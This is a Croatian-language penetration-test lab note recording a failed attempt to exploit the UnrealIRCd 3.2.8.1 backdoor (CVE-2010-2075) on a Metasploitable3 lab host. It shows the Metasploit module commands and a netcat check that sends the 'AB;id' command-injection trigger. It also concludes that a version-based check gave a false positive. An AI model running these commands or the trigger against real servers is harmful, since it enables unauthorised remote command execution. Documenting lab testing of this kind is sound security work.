# E05 - Pokušaj: UnrealIRCd backdoor (CVE-2010-2075) - negativan rezultat

**Cilj:** iskoristiti poznati backdoor u UnrealIRCd-u, otkrivenom u E01 na portovima 6667/6697/8067.

**Preduvjeti:** UnrealIRCd 3.2.8.1 na portu 6667 (iz E01).

**Alat:** Metasploit Framework (exploit/unix/irc/unreal_ircd_3281_backdoor), ručna provjera preko netcat

**Postupak:**

    use exploit/unix/irc/unreal_ircd_3281_backdoor
    set RHOSTS 10.10.10.100
    set LHOST 10.10.10.10
    run
    # "target appears to be vulnerable" ali sesija se nikad nije otvorila
    # ručna provjera:
    nc 10.10.10.100 6667
    AB;id
    # odgovor: "You have not registered" - backdoor nije izvršio naredbu

**Ishod:** exploit nije uspio ni s dva različita payloada (meterpreter preko HTTP-a, reverse_bash). Ručna provjera potvrđuje da backdoor nije prisutan - poslana magic sekvenca "AB;" je protumačena kao obična IRC naredba, ne kao okidač za izvršavanje koda.

**Dokazi:** evidence/E05/capture.pcap

**Zaključak/ograničenja:** iako Nmap i Metasploitov interni "check" prepoznaju verziju servisa (3.2.8.1) kao ranjivu, stvarna ranjivost zahtijeva specifično zaraženu (trojanized) arhivu izvornog koda s ugrađenim backdoorom. Ova instalacija na Metasploitable3 očito koristi čist build iste verzije. Ovo je koristan primjer gdje provjera temeljena samo na broju verzije (version-based check) daje lažno pozitivan rezultat - stvarna iskoristivost zahtijeva dodatnu, ručnu verifikaciju. Vrijedan nalaz za usporedbu pouzdanosti alata.
